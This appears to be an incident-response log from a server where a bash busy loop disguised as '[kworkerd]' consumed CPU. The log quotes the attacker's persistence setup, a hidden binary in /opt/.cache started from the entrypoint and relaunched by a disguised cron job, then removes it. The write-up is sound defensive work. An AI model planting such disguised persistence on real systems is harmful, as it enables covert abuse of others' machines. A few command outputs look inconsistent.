## What happened
root@srv-01:/# ps aux --sort=-%cpu | head -5
USER         PID %CPU %MEM    VSZ   RSS TTY      STAT START   TIME COMMAND
root          14 24.9  0.0   4336  3444 ?        R    13:54   1:11 [kworkerd] -c while :; do :; done
root          19  0.0  0.0   4600  4000 pts/0    Ss   13:56   0:00 /bin/bash
root           1  0.0  0.0  12036  8064 ?        Ss   13:54   0:00 sshd: /usr/sbin/sshd -D -e [listener] 0 of 10-100 startups
root          12  0.0  0.0   3820  1912 ?        Ss   13:54   0:00 /usr/sbin/cron -P
root@srv-01:/# ls -l /proc/14/exe
lrwxrwxrwx 1 root root 0 Nov 21 14:00 /proc/14/exe -> /usr/bin/bash
root@srv-01:/# ls -l /proc/13/exe
lrwxrwxrwx 1 root root 0 Nov 21 14:00 /proc/13/exe -> /usr/bin/bash
## Root cause
root@srv-01:/# cat /entrypoint.sh
service cron start >/dev/null
[ -x /opt/.cache/kworkerd ] && nohup /opt/.cache/kworkerd >/dev/null 2>&1 &
exec /usr/sbin/sshd -D -e
root@srv-01:/# cat /etc/cron.d/
.placeholder  e2scrub_all   sys-update
root@srv-01:/# cat /etc/cron.d/sys-update
* * * * * root pgrep -f ^.kworkerd >/dev/null || nohup /opt/.cache/kworkerd >/dev/null 2>&1 &
## Actions taken
root@srv-01:/# kill -9 13
root@srv-01:/# kill -9 14
root@srv-01:/# rm -rf /etc/cron.d/sys-update
root@srv-01:/# rm -rf /opt/.cache/kworkerd
root@srv-01:/# rm -rf /entrypoint.sh
